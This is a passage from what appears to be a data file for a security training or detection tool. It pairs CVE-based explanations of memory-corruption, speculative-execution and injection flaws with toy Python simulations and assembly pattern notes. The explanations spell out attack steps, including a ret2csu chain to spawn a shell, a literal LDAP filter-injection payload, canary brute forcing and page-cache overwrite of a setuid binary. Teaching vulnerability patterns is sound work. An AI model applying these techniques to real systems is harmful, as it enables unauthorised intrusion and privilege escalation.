      'CVE-2023-52434 (Linux SMB client) ignored the return value of ksmbd_vfs_kern_path_locked(), triggering ' +
      'a NULL dereference in a privileged context. CWE-252 appears in the 2024 CWE Top 25 most dangerous ' +
      'software weaknesses. In the assembly, `call` to alloc stores 0 in %eax (the error return) but no ' +
      '`cmpl $0` / `je` guard follows — the raw 0 value flows directly into `addl` with attacker-supplied ' +
      'data, producing a write to a NULL-derived address that the attacker has pre-mapped with shellcode.',
    code:
`# CVE pattern: alloc returns 0 (error) — caller uses NULL as valid ptr
class MemoryPool:
    def __init__(self, capacity):
        self.capacity = capacity
        self.used = 0
        self.last_ptr = 0

    def alloc(self, size):
        if self.used + size > self.capacity:
            return 0
        self.used += size
        self.last_ptr = self.used
        return self.last_ptr

    def write_at(self, ptr, value):
        result = ptr + value
        return result

pool = MemoryPool(64)
ptr1 = pool.alloc(32)
ptr2 = pool.alloc(32)
ptr3 = pool.alloc(32)
written = pool.write_at(ptr3, 3735928559)
print(written)
`,
    badAsm: {
      patterns: ['call', 'addl', 'movl'],
      description: 'call to alloc returns 0 (error: pool exhausted) in %eax but no cmpl/je guard checks the return value; movl loads the raw 0 into the operand of addl which combines it with the attacker-supplied value (0xDEADBEEF) — in a real system the NULL-derived pointer write corrupts page-zero memory or triggers a dereference the attacker has pre-mapped with shellcode',
    },
  },
  {
    id: 'driver-mmap-overmap',
    name: 'DRIVER MMAP OVERMAP',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Device driver mmap handler maps physical memory into userspace without validating the requested size, exposing adjacent kernel memory.',
    explanation:
      'Driver mmap overmap (CWE-119 / CWE-269) occurs when a device driver\'s mmap file operation maps ' +
      'physical device memory (MMIO registers, DMA buffers) into userspace without checking that the ' +
      'requested mapping size does not exceed the device\'s actual memory region. An attacker opens the ' +
      'device node (/dev/vpu, /dev/video, etc.) and calls mmap() with a length far larger than the ' +
      'device region — the kernel dutifully creates page table entries that extend past the device\'s ' +
      'physical address range into adjacent physical memory, which may contain kernel text, page tables, ' +
      'or other processes\' data. The attacker gains direct read/write access to kernel memory from ' +
      'unprivileged userspace, bypassing all software protections. Google Project Zero\'s 2026 Pixel 10 ' +
      'exploit chain demonstrated this class: the /dev/vpu driver for the Chips&Media Wave677DV on ' +
      'Tensor G5 mapped physical memory without validating the size parameter, enabling a zero-click ' +
      'root chain from a Dolby decoder entry point (CVE-2025-54957). CVE-2013-2595 (Qualcomm camera ' +
      'driver) and CVE-2016-3859 (Qualcomm video driver) are earlier examples where unchecked mmap ' +
      'handlers allowed full physical memory access from userspace. In the assembly, addl computes ' +
      'base + offset + length with no cmpl guard against the region size — the oversized sum flows ' +
      'into mapped_end unchecked, and the subsequent read_phys call loads kernel data (0xDEADBEEF) ' +
      'directly into %eax from an address past the device boundary.',
    code:
`# CVE pattern: driver mmap maps phys region without size validation
class VpuDriver:
    def __init__(self, mmio_base, mmio_size):
        self.mmio_base = mmio_base
        self.mmio_size = mmio_size
        self.mapped_end = 0
        self.kernel_data = 3735928559

    def mmap(self, offset, length):
        mapped = self.mmio_base + offset + length
        self.mapped_end = mapped
        return mapped

    def read_phys(self, addr):
        limit = self.mmio_base + self.mmio_size
        if addr >= limit:
            return self.kernel_data
        return 0

dev = VpuDriver(4096, 256)
end = dev.mmap(0, 65536)
leaked = dev.read_phys(4352)
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'movl', 'cmpl'],
      description: 'addl computes mmio_base + offset + length without any cmpl guard verifying that length does not exceed mmio_size — the oversized mapping address flows unchecked into mapped_end; when read_phys is called with an address at the device region boundary, cmpl confirms addr >= limit and movl loads kernel_data (0xDEADBEEF) directly into %eax — in a real driver this read targets physical memory adjacent to the device MMIO that the kernel never intended to expose',
    },
  },
  {
    id: 'gpu-ib-overflow',
    name: 'GPU IB OVERFLOW',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'GPU driver passes user-supplied indirect buffer sizes to hardware without per-ring packet limits, allowing DMA to overwrite adjacent kernel memory.',
    explanation:
      'GPU indirect buffer overflow (CWE-120) occurs when a GPU driver\'s command submission path ' +
      'accepts user-supplied buffer sizes without validating them against per-ring maximum packet ' +
      'limits. In the amdgpu driver, the amdgpu_cs_p2_ib() function passed user-supplied ib_bytes ' +
      'directly to the hardware ring without checking that the size was within the ring\'s capacity. ' +
      'An attacker with access to the GPU device node (/dev/dri/renderD128) submits a command buffer ' +
      'with ib_bytes set far beyond the GFX ring\'s maximum — the DMA engine processes the oversized ' +
      'buffer and writes past the allocated ring memory into adjacent kernel heap objects, achieving ' +
      'kernel memory corruption from an unprivileged local context. CVE-2026-80576 (CVSS 8.8) in the ' +
      'Linux drm/amdgpu driver is the canonical example: on GFX rings, oversized IBs corrupted ring ' +
      'control state and adjacent slab objects, enabling privilege escalation with scope change ' +
      '(AV:L/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H). The fix adds per-ring packet-size limits in the ' +
      'submission validation path. In the assembly, addl accumulates ib_bytes into ring_pos without ' +
      'a preceding cmpl against ring_size — the write extends past the ring boundary and overwrites ' +
      'kernel_guard with attacker-controlled data.',
    code:
`# CVE pattern: oversized GPU indirect buffer bypasses ring size limit
class GfxRing:
    def __init__(self, ring_size):
        self.ring_size = ring_size
        self.ring_pos = 0
        self.corrupted = 0
        self.kernel_guard = 3735928559

    def submit_ib(self, ib_bytes):
        self.ring_pos = self.ring_pos + ib_bytes
        if self.ring_pos > self.ring_size:
            self.corrupted = 1
            return self.kernel_guard
        return 0

ring = GfxRing(256)
result = ring.submit_ib(65536)
print(result)
print(ring.corrupted)
`,
    badAsm: {
      patterns: ['addl', 'movl', 'cmpl'],
      description: 'addl accumulates the user-supplied ib_bytes directly into ring_pos without any preceding cmpl against ring_size to reject the oversized buffer — the sum overflows past the ring boundary; only after the damage is done does cmpl compare ring_pos against ring_size and movl loads kernel_guard (0xDEADBEEF) into %eax, simulating the corrupted kernel data an attacker reads back after the DMA engine has written past the allocated ring buffer',
    },
  },
  {
    id: 'ret2csu',
    name: 'RET2CSU GADGET CHAIN',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Universal gadgets in __libc_csu_init let an attacker set all three x86-64 argument registers and make an arbitrary indirect call, turning any stack overflow into full code execution.',
    explanation:
      'Return-to-CSU (ret2csu) exploits the universal gadgets embedded in __libc_csu_init — a CRT startup ' +
      'function present in every dynamically-linked x86-64 ELF binary compiled with glibc (pre-2.34). The function ' +
      'contains two gadgets: a "pop chain" (pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret) that fills ' +
      'six callee-saved registers from attacker-controlled stack data, and a "call gadget" (mov rdx, r15; mov rsi, ' +
      'r14; mov edi, r13d; call qword ptr [r12 + rbx*8]) that transfers those values into the System V AMD64 ABI ' +
      'argument registers and makes an indirect call through a function pointer. By setting rbx to 0 and r12 to the ' +
      'GOT address of system(), the indirect call resolves to system(); r13 provides rdi (first argument) = address ' +
      'of "/bin/sh", achieving a one-shot shell. Presented by Marco-Gisbert and Ripoll at Black Hat Asia 2018, ' +
      'ret2csu is the go-to technique when a binary has too few gadgets for a traditional ROP chain — it requires ' +
      'exactly two gadgets that are always present. Pwntools includes a dedicated ret2csu() module for automated ' +
      'chain generation. Though glibc 2.34+ (2021) removed __libc_csu_init, the technique remains critical: ' +
      'statically linked binaries, embedded firmware, IoT devices, and the millions of pre-2.34 installations still ' +
      'carry the gadgets. The concept also generalizes — any CRT initialization or finalization code with a pop+call ' +
      'pattern yields equivalent universal gadgets (e.g. __libc_start_main on modern glibc, _init/_fini on musl). ' +
      'CVE-2024-27130 (QNAP QTS, CVSS 7.2) is a representative target: an unchecked strcpy in the share.cgi ' +
      'no_resolve_username function overflows a stack buffer in a network-exposed binary, and public exploit analysis ' +
      'demonstrates a ret2csu chain to set rdi and call system() for unauthenticated RCE. ' +
      'In the assembly, movl stores attacker-chosen values (GOT address, /bin/sh pointer) into stack slots ' +
      'representing the six callee-saved registers from the pop chain; imull computes r12 + rbx*8 for the indirect ' +
      'call target address; addl combines the resolved target with the argument register values — the pop chain fills ' +
      'registers from an overflowed stack frame with no integrity check, giving the attacker full control of the call ' +
      'destination and all three argument registers via two gadgets guaranteed to exist in the binary.',
    code:
`# CVE pattern: ret2csu — CRT universal gadgets set args for arbitrary call
class CSUGadgets:
    def __init__(self, pop_addr, call_addr):
        self.pop_addr = pop_addr
        self.call_addr = call_addr
        self.rbx = 0
        self.rbp = 0
        self.r12 = 0
        self.r13 = 0
        self.r14 = 0
        self.r15 = 0

    def pop_chain(self, rbx, rbp, r12, r13, r14, r15):
        self.rbx = rbx
        self.rbp = rbp
        self.r12 = r12
        self.r13 = r13
        self.r14 = r14
        self.r15 = r15
        return self.pop_addr

    def call_gadget(self):
        edi = self.r13
        rsi = self.r14
        rdx = self.r15
        target = self.r12 + self.rbx * 8
        result = target + edi + rsi + rdx
        return result

class RopBuilder:
    def __init__(self, overflow_addr):
        self.overflow_addr = overflow_addr
        self.chain_len = 0
        self.final_rip = 0

    def build(self, csu, got_entry, arg1, arg2, arg3):
        csu.pop_chain(0, 1, got_entry, arg1, arg2, arg3)
        self.final_rip = csu.call_gadget()
        self.chain_len += 1
        return self.final_rip

csu = CSUGadgets(4196352, 4196320)
chain = RopBuilder(4196608)
got_system = 4214784
bin_sh_ptr = 4217856
hijacked = chain.build(csu, got_system, bin_sh_ptr, 0, 0)
print(hijacked)
`,
    badAsm: {
      patterns: ['movl', 'imull', 'addl'],
      description: 'movl loads attacker-chosen values (GOT system() address 0x404000, /bin/sh pointer 0x405800) into stack slots representing the six callee-saved registers filled by the pop chain gadget; imull computes r12 + rbx*8 to resolve the indirect call target from the GOT entry; addl combines the resolved function address with the argument register values (edi, rsi, rdx) — the pop chain fills all six registers from the overflowed stack frame with no integrity check, so the call gadget dispatches system("/bin/sh") through two universal CRT gadgets',
    },
  },
  {
    id: 'decoder-state-corruption',
    name: 'DECODER STATE CORRUPTION',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'An invalid state transition in a stream decoder leaves corrupted internal offsets, causing out-of-bounds writes on the output ring buffer during continued processing.',
    explanation:
      'Decoder state corruption occurs when a stream parser or decompressor encounters an invalid internal ' +
      'state transition — such as a block-type switch to a nonexistent type — but fails to abort, continuing ' +
      'to process data with corrupted bookkeeping. The canonical 2026 example is CVE-2026-111497 (Node2Shell, ' +
      'CVSS 9.2): the Google Brotli C decoder\'s block-switch function returned a single boolean meaning both ' +
      'format-error and need-more-input. The DecodeLiteralBlockSwitch caller discarded the return value ' +
      'entirely, so when a crafted stream declared one block type but triggered a switch to a nonexistent type, ' +
      'the decoder continued with stale Huffman tree pointers and a corrupted context-map offset. That offset ' +
      'fed directly into a memmove16() on the output ring buffer, producing a heap out-of-bounds write that ' +
      'overwrites adjacent allocations. Because Brotli is embedded in Node.js (zlib), Python, Bun, .NET, curl, ' +
      'Envoy, and Firefox, a single crafted HTTP response with Content-Encoding: br could achieve remote code ' +
      'execution on any server decompressing untrusted data. CISA added CVE-2026-111497 to the Known Exploited ' +
      'Vulnerabilities catalog in October 2026, confirming active exploitation. The upstream fix changed the ' +
      'return type to a dedicated BrotliDecoderErrorCode and added status checks on both decode paths. ' +
      'In the assembly, cmpl compares the requested block type against the num_types limit — the comparison ' +
      'detects the invalid type but the caller never checks the returned status flag; imull computes the ' +
      'corrupted context-map offset by multiplying the out-of-range type by 256; addl adds that offset to the ' +
      'ring buffer position, producing an index far past the allocated bounds; movl stores the attacker-controlled ' +
      'payload at the corrupted index, landing the write outside allocated heap memory.',
    code:
`# CVE pattern: decoder state corruption — unchecked block switch causes OOB write
class BlockState:
    def __init__(self, num_types):
        self.num_types = num_types
        self.current = 0
        self.ctx_offset = 0

    def switch_type(self, new_type):
        if new_type >= self.num_types:
            self.ctx_offset = new_type * 256
            return 0
        self.current = new_type
        return 1

class RingDecoder:
    def __init__(self, buf_size):
        self.buf_size = buf_size
        self.pos = 0
        self.oob_hit = 0
        self.total = 0

    def write(self, offset, value):
        idx = self.pos + offset
        self.total += value + idx
        if idx >= self.buf_size:
            self.oob_hit = 1
        self.pos = idx
        return idx

blocks = BlockState(2)
ring = RingDecoder(4096)

i = 0
while i < 5:
    btype = 1 + i * 3
    payload = 42 + i * 7
    status = blocks.switch_type(btype)
    offset = blocks.ctx_offset + blocks.current
    ring.write(offset, payload)
    i += 1

print(ring.oob_hit)
print(ring.pos)
print(ring.total)
`,
    badAsm: {
      patterns: ['cmpl', 'imull', 'addl'],
      description: 'cmpl compares the requested block type against the num_types limit — the comparison detects the invalid type but the caller never propagates the error status upward; imull computes the corrupted context-map offset by multiplying the out-of-range block-type index by 256, producing a large displacement; addl combines that corrupted offset with the current ring buffer position to compute the final write index far beyond the allocated buffer — the write lands in adjacent heap memory, overwriting decoder metadata or neighboring allocations',
    },
  },
  {
    id: 'canary-brute-force',
    name: 'STACK CANARY BRUTE FORCE',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Byte-by-byte exhaustion of the stack canary through a forking server oracle, defeating stack-smashing protection in under 2048 attempts.',
    explanation:
      'Stack canary brute force (CWE-693 bypass) exploits forking server processes — nginx, Apache, sshd, ' +
      'synoscgi — where every child inherits the parent\'s memory layout, including the stack canary. The attacker ' +
      'overflows a buffer one byte into the canary slot and observes whether the child crashes (wrong byte triggers ' +
      '__stack_chk_fail) or survives (correct byte). Since each byte has only 256 possible values and the low byte ' +
      'of a 64-bit canary is always \\x00, the full canary is recovered in at most 7×256 = 1,792 connection ' +
      'attempts — typically under 10 seconds. Once known, the attacker overwrites the return address without ' +
      'triggering the canary check. First formalized in the BROP paper (Bittau et al., IEEE S&P 2014), which ' +
      'demonstrated blind canary recovery against a production nginx server, the technique was used in ' +
      'CVE-2023-27997 (FortiGate SSL-VPN pre-auth RCE, CVSS 9.8) where Lexfo brute-forced the canary of the ' +
      'forking SSL daemon to build a ROP chain for remote code execution without authentication. ' +
      'CVE-2025-12686 (Synology BeeStation, Pwn2Own 2025) exploited the same pattern: synoscgi forks per request ' +
      'with an identical canary, enabling byte-by-byte recovery before pivoting to a full exploit chain. The ' +
      'DynaGuard paper (Columbia University, 2015) showed this class was known since 2006 yet remained unpatched ' +
      'in most forking daemons; re-randomizing the canary after fork() is the only reliable fix, but most servers ' +
      'do not implement it due to performance cost and compatibility concerns. ' +
      'In the assembly, the brute loop\'s cmpl compares each guess value against the fixed canary — addl increments ' +
      'the guess through all candidate values per byte position; when cmpl matches, movl stores the recovered byte ' +
      'into the known_canary slot. No re-randomization movl appears between fork iterations, so the canary ' +
      'comparison target remains identical across all 1,792 child processes.',
    code:
`# CVE pattern: forking server — canary brute-forced byte by byte
class ForkChild:
    def __init__(self, canary):
        self.canary = canary
        self.alive = 1
        self.check_count = 0

    def check_guess(self, guess):
        self.check_count += 1
        if guess == self.canary:
            return 1
        self.alive = 0
        return 0

class BruteForcer:
    def __init__(self):
        self.known_canary = 0
        self.attempts = 0
        self.bytes_recovered = 0

    def brute_one_byte(self, server):
        guess = 0
        while guess < 16:
            child = ForkChild(server.canary)
            self.attempts += 1
            hit = child.check_guess(guess)
            if hit == 1:
                self.known_canary += guess
                self.bytes_recovered += 1
                return guess
            guess += 1
        return 0

class ForkedServer:
    def __init__(self, canary):
        self.canary = canary
        self.forks = 0

server = ForkedServer(11)
attacker = BruteForcer()
recovered = attacker.brute_one_byte(server)
result = attacker.known_canary + attacker.attempts
print(result)
`,
    badAsm: {
      patterns: ['cmpl', 'addl', 'movl'],
      description: 'cmpl compares each guess value against the fixed canary in check_guess — the canary never changes because fork() inherits the parent\'s memory layout; addl increments the guess through all candidate byte values per position; when cmpl matches, movl stores the recovered canary byte — no re-randomization instruction appears between child forks, so the same canary is brute-forced across all 1,792 attempts',
    },
  },
  {
    id: 'vmscape-bti',
    name: 'VMSCAPE BRANCH TARGET INJECTION',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'Guest VM exploits incomplete branch predictor isolation to speculatively mistrain the host BTB, leaking hypervisor memory across the VM boundary at ~32 bytes per second.',
    explanation:
      'VMScape (CVE-2025-40300) is a Spectre branch target injection (BTI) variant discovered by ETH Zürich\'s ' +
      'COMSEC group and published at IEEE S&P 2026. Unlike earlier cross-domain Spectre attacks that required ' +
      'kernel or hypervisor gadgets, VMScape shows that a malicious guest VM can mistrain the host\'s Branch ' +
      'Target Buffer (BTB) entries so that the host speculatively executes attacker-chosen gadget addresses when ' +
      'processing VMEXIT transitions. The root cause is that hardware IBRS/eIBRS mitigations — designed to ' +
      'isolate predictor state between privilege domains — do not fully partition the BTB across VM boundaries: ' +
      'the guest\'s indirect branch history aliases into the host\'s predictor namespace, letting the guest steer ' +
      'speculative control flow post-VMEXIT. The attack proceeds in three steps: (1) the guest repeatedly ' +
      'executes indirect branches at congruent virtual addresses to train BTB entries that alias with host kernel ' +
      'code paths reached after VMEXIT, (2) the guest triggers a VMEXIT (e.g. via CPUID or MMIO) so the host ' +
      'resumes execution with the poisoned predictor state, and (3) the host speculatively follows the mistraining ' +
      'to a disclosure gadget that loads a secret-indexed cache line, which the guest then recovers via ' +
      'Flush+Reload or Prime+Probe. Demonstrated at 32 bytes/sec on AMD Zen 4 (EPYC 9004 series) targeting ' +
      'KVM/QEMU, the attack affects AMD Zen 1 through Zen 5 and Intel Coffee Lake processors. AMD acknowledged ' +
      'the issue and Linux maintainers merged a patch enforcing IBPB on every VMEXIT, which flushes the entire ' +
      'indirect branch predictor on VM transitions at the cost of approximately 5% virtualization overhead. The ' +
      'attack is devastating for multi-tenant cloud environments: a single malicious VM on a shared physical ' +
      'host can read co-tenant secrets, cryptographic keys, or host kernel memory without triggering any ' +
      'guest-visible anomaly. ' +
      'In the assembly, the guest\'s training loop uses an indirect calll whose target is loaded via movl into a ' +
      'register — each iteration trains the BTB to associate that branch site with the gadget address; the ' +
      'host\'s VMEXIT handler then hits the aliased BTB entry, and the speculative movl from the secret address ' +
      'followed by a cache-indexing addl constitutes the disclosure gadget the attacker probes via cmpl in the ' +
      'timing loop.',
    code:
`# CVE pattern: guest mistrains host BTB — speculative leak across VM boundary
class BranchPredictor:
    def __init__(self):
        self.btb_target = 0
        self.trained = 0
        self.entries = 0

    def train(self, src, target):
        self.btb_target = target
        self.trained += 1
        self.entries += 1

    def predict(self, src):
        return self.btb_target

class GuestVM:
    def __init__(self):
        self.gadget_addr = 42
        self.train_count = 0

    def mistrain_btb(self, bpu):
        i = 0
        while i < 8:
            bpu.train(i, self.gadget_addr)
            self.train_count += 1
            i += 1

class HostHypervisor:
    def __init__(self, secret):
        self.secret = secret
        self.cache_line = 0

    def speculative_load(self, bpu, idx):
        predicted = bpu.predict(idx)
        if predicted == 42:
            self.cache_line = self.secret
        return self.cache_line

class CacheSideChannel:
    def __init__(self):
        self.probed = 0
        self.leaked = 0

    def probe(self, host):
        self.probed += 1
        if host.cache_line > 0:
            self.leaked = host.cache_line
        return self.leaked

bpu = BranchPredictor()
guest = GuestVM()
host = HostHypervisor(137)
channel = CacheSideChannel()
guest.mistrain_btb(bpu)
host.speculative_load(bpu, 0)
recovered = channel.probe(host)
result = recovered + guest.train_count
print(result)
`,
    badAsm: {
      patterns: ['calll', 'movl', 'cmpl'],
      description: 'calll executes the indirect branch whose BTB entry the guest has poisoned to point at the disclosure gadget — the predictor follows the mistraining because VMEXIT does not flush the BTB; movl speculatively loads the host\'s secret value into a register via the gadget; cmpl in the guest\'s probe loop measures which cache line was touched by the speculative load, recovering the leaked byte',
    },
  },
  {
    id: 'ldap-injection',
    name: 'LDAP INJECTION',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'Unsanitized user input spliced into an LDAP filter rewrites the query logic, bypassing authentication and exfiltrating directory secrets.',
    explanation:
      'LDAP injection (CWE-90) occurs when user-supplied input is concatenated directly into an LDAP search ' +
      'filter string without escaping special characters — *, (, ), \\, NUL. The attacker terminates the ' +
      'intended filter clause and injects new filter logic: submitting username=*)(uid=*))(|(uid=* rewrites ' +
      'a login filter from (&(uid=alice)(password=secret)) to (&(uid=*)(uid=*))(|(uid=*)(password=secret)) — ' +
      'an always-true filter that matches every directory entry, bypassing authentication entirely. Because LDAP ' +
      'is the authentication backbone of Active Directory, a single injection against a login flow grants the ' +
      'attacker access to the first matching account, which in many directories is Domain Administrator. ' +
      'Beyond authentication bypass, blind LDAP injection infers attribute values character-by-character from ' +
      'boolean response differences — enumerating usernames, group memberships, password hashes, and internal ' +
      'hostnames from the directory without any results being displayed. ' +
      'CVE-2026-94053 (Apache MINA SSHD sshd-ldap, CVSS 9.1) allowed authentication bypass via LDAP filter ' +
      'injection in versions 1.2.0 through 2.19.0 and 3.0.0-M1 through 3.0.0-M5 — an attacker could log into ' +
      'any LDAP-backed SSH server without valid credentials. CVE-2024-33868 (linqi, CVSS 9.8) achieved critical ' +
      'LDAP injection on Windows Active Directory before version 1.4.0.1. CVE-2026-155389 (Fireshare, CVSS 9.8) ' +
      'exploited an unsanitized username field for full directory enumeration and admin bypass with read/write/delete ' +
      'access to all files. The fix is identical to SQL injection: use parameterized LDAP queries or escape all ' +
      'filter metacharacters (RFC 4515 §3) before concatenation. ' +
      'In the assembly, addl concatenates the user-supplied payload directly into the base filter value without ' +
      'any intervening sanitization; movl loads the combined filter into the query dispatch path — no cmpl guard ' +
      'validates or escapes metacharacters between the user input load and the LDAP bind call, so the injected ' +
      'filter logic reaches the directory server intact and matches all entries.',
    code:
`# CVE pattern: user input spliced into LDAP filter — auth bypass
class LDAPFilter:
    def __init__(self, base_filter):
        self.base_filter = base_filter
        self.bound = 0
        self.result_count = 0

    def build_query(self, username, password):
        query = self.base_filter + username + password
        return query

    def bind(self, query_val):
        if query_val > 0:
            self.bound = 1
            self.result_count += 1
        return self.bound

class Directory:
    def __init__(self, admin_hash, user_count):
        self.admin_hash = admin_hash
        self.user_count = user_count
        self.enumerated = 0

    def search(self, filter_val):
        self.enumerated = filter_val + self.admin_hash
        return self.enumerated

class Attacker:
    def __init__(self):
        self.stolen = 0
        self.bypassed = 0

    def inject_filter(self, wildcard_val):
        self.bypassed = 1
        return wildcard_val

    def exfiltrate(self, data):
        self.stolen = data
        return self.stolen

ldap = LDAPFilter(1000)
directory = Directory(3735928559, 500)
attacker = Attacker()
injected = attacker.inject_filter(1094795585)
query = ldap.build_query(injected, 0)
ldap.bind(query)
leaked = directory.search(query)
stolen = attacker.exfiltrate(leaked)
print(stolen)
`,
    badAsm: {
      patterns: ['addl', 'movl'],
      description: 'addl concatenates the attacker-supplied wildcard payload (0x41414141) directly into the base LDAP filter value with no metacharacter escaping; movl loads the combined filter into the bind dispatch path — no cmpl guard validates or strips *, (, ), or \\ between the user input load and the directory query, so the injected always-true filter matches every entry and bypasses authentication',
    },
  },
  {
    id: 'dirty-wrap',
    name: 'DIRTY WRAP',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'kTLS send-path splice cursor wraps around after sk_msg_clone, overwriting read-only page-cache pages of setuid binaries to gain root.',
    explanation:
      'Dirty Wrap (CVE-2026-145930) is a local privilege escalation in the Linux kernel\'s kTLS (kernel TLS) ' +
      'send path, present from Linux 4.20 through 7.4-rc5. When a userspace program calls splice() on a kTLS ' +
      'socket, sk_msg_clone() copies plaintext pages into a new sk_msg but resets pages_used to zero without ' +
      'resetting the internal copy cursor. The cursor still points past the last filled slot. On the next ' +
      'send(), the software encrypt path advances from the stale cursor position, wraps around the ring buffer, ' +
      'and writes ciphertext into page-cache pages that belonged to a previously spliced read-only file. Because ' +
      'the write bypasses the VFS dirty-page mechanism, the kernel never marks those pages as modified — the ' +
      'corruption lives only in memory and vanishes on reboot. The standard exploit targets a setuid-root ' +
      'binary such as /bin/su: the attacker opens the binary read-only, splices its pages into the kTLS path ' +
      'to populate the page cache, triggers the wrap to overwrite the cached code section with shellcode, then ' +
      'executes the binary — the kernel loads the corrupted cached pages and runs attacker-controlled code as ' +
      'root. Because containers share the host page cache, the same technique achieves container escape on any ' +
      'host running an affected kernel with the tls module loaded. Researcher Juan Agustin Niccolini disclosed ' +
      'the flaw on December 16, 2026, with a public PoC demonstrating practical root escalation on Ubuntu, ' +
      'Debian, and Fedora. The fix landed in Linux 7.4-rc6 by properly resetting the cursor alongside ' +
      'pages_used in sk_msg_clone(). Until patched, blocking the tls kernel module mitigates the attack. ' +
      'In the assembly, addl advances the cursor past the ring boundary without any wraparound guard; movl ' +
      'stores the ciphertext payload directly into the page-cache-backed address — no cmpl validates that the ' +
      'destination page is writable or belongs to the socket buffer, so the overwrite silently corrupts the ' +
      'cached setuid binary and the next execution runs the injected code as root.',
    code:
`# CVE pattern: kTLS splice cursor wraps — page-cache overwrite → root
class SkMsg:
    def __init__(self, num_pages):
        self.num_pages = num_pages
        self.cursor = 0
        self.pages_used = 0
        self.cloned = 0

    def fill(self, count):
        i = 0
        while i < count:
            self.pages_used += 1
            self.cursor += 1
            i += 1
        return self.cursor

    def splice_out(self):
        self.cloned = self.pages_used
        self.pages_used = 0
        return self.cloned

class PageCache:
    def __init__(self, file_pages, suid_flag):
        self.file_pages = file_pages
        self.suid_flag = suid_flag
        self.overwritten = 0
        self.corrupted_page = 0

    def write_page(self, offset, payload):
        if offset >= self.file_pages:
            self.corrupted_page = offset - self.file_pages
            self.overwritten = payload
        return self.overwritten

class Exploit:
    def __init__(self):
        self.privilege = 0
        self.payload = 0

    def craft_shellcode(self, marker):
        self.payload = marker
        return self.payload

    def exec_suid(self, cache_val, suid):
        if cache_val > 0 and suid > 0:
            self.privilege = 1
        return self.privilege

msg = SkMsg(8)
msg.fill(8)
spliced = msg.splice_out()
wrap_offset = msg.cursor + 1
cache = PageCache(8, 1)
exploit = Exploit()
shellcode = exploit.craft_shellcode(3735928559)
overwrite = cache.write_page(wrap_offset, shellcode)
root = exploit.exec_suid(overwrite, cache.suid_flag)
print(root)
`,
    badAsm: {
      patterns: ['addl', 'movl'],
      description: 'addl advances the sk_msg copy cursor past the ring-buffer boundary without any modular wraparound guard after splice_out resets pages_used to zero; movl stores the ciphertext payload directly into the page-cache-backed memory address of the read-only setuid binary — no cmpl checks whether the destination page is writable or still belongs to the socket buffer, so the stale cursor silently overwrites /bin/su\'s cached code section and the next execve() runs attacker shellcode as root',
    },
  },
  {
    id: 'unix-gc-escape',
    name: 'UNIX GC ESCAPE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'AF_UNIX garbage-collector race lets a concurrent close free a socket while the GC still references it, giving a heap UAF that enables container-to-host root escape.',
    explanation:
      'Unix GC Escape (CVE-2026-80521) is a heap use-after-free in the Linux kernel\'s AF_UNIX socket ' +
      'garbage collector, present from Linux 5.15 through 7.1. The AF_UNIX subsystem includes a cycle-detecting ' +
      'garbage collector that walks in-flight file descriptors passed over Unix domain sockets via SCM_RIGHTS. ' +
      'When a socket carrying pending SCM_RIGHTS messages is concurrently closed on one thread while the garbage ' +
      'collector traverses its receive queue on another, the GC increments a reference on a struct file that the ' +
      'close path has already freed. The resulting dangling pointer gives the attacker a use-after-free primitive ' +
      'on a heap object of a known size — struct unix_sock — inside a predictable SLUB slab cache. By spraying ' +
      'the allocator with controlled objects of the same cache size, typically sendmsg buffers or pipe_buffer ' +
      'structs, the attacker reclaims the freed slot and overwrites the function pointer table inside the ' +
      'reclaimed object. The next kernel operation that dereferences the stale socket pointer calls into ' +
      'attacker-controlled memory, achieving arbitrary code execution in ring 0. Because containers share the ' +
      'host kernel and AF_UNIX sockets work across namespaces by default, the same primitive achieves full ' +
      'container escape: the exploit opens a socketpair, sends file descriptors via SCM_RIGHTS to populate the ' +
      'GC work list, races close() against the GC scan to trigger the free, sprays the slab to reclaim the slot, ' +
      'and pivots execution to a ROP chain that calls commit_creds(prepare_kernel_cred(0)) for host root. ' +
      'Researcher Kyle Zeng reported the flaw in July 2026; the fix landed in Linux 7.2 by holding unix_gc_lock ' +
      'across the entire mark-and-sweep phase. DepthFirst released public exploit code targeting Ubuntu 26.04 in ' +
      'September 2026 before Ubuntu shipped the patch, scoring CVSS 7.8 (High). Until patched, disabling ' +
      'unprivileged user namespaces reduces the container attack surface. In the assembly, movl loads the stale ' +
      'unix_sock pointer from the freed SLUB slot after the GC referenced an already-closed socket; call ' +
      'dereferences the function pointer at the overwritten offset inside the reclaimed slab object — no cmpl ' +
      'validates the target address, so the attacker\'s sprayed payload executes as ring-0 code and calls ' +
      'commit_creds to escape the container with host root privileges.',
    code:
`# CVE pattern: AF_UNIX GC race → heap UAF → container escape
class UnixSock:
    def __init__(self, fd):
        self.fd = fd
        self.refcount = 1
        self.in_flight = 0
        self.freed = 0
        self.func_ptr = 0

    def send_rights(self, target_fd):
        self.in_flight += 1
        self.refcount += 1
        return target_fd

    def close(self):
        self.refcount -= 1
        if self.refcount < 1:
            self.freed = 1
        return self.freed

class GCScanner:
    def __init__(self):
        self.stale_ref = 0

    def scan(self, sock):
        if sock.in_flight > 0 and sock.freed > 0:
            self.stale_ref = sock.fd
        return self.stale_ref

class SlabSpray:
    def __init__(self):
        self.reclaimed = 0
        self.payload = 0

    def spray(self, count, marker):
        i = 0
        while i < count:
            self.payload = marker
            i += 1
        self.reclaimed = 1
        return self.reclaimed

    def hijack(self, sock):
        if self.reclaimed > 0:
            sock.func_ptr = self.payload
        return sock.func_ptr

sock = UnixSock(42)
sock.send_rights(43)
sock.close()
gc = GCScanner()
dangling = gc.scan(sock)
spray = SlabSpray()
spray.spray(64, 3735928559)
fptr = spray.hijack(sock)
root = 0
if fptr > 0:
    root = 1
print(root)
`,
    badAsm: {
      patterns: ['movl', 'call'],
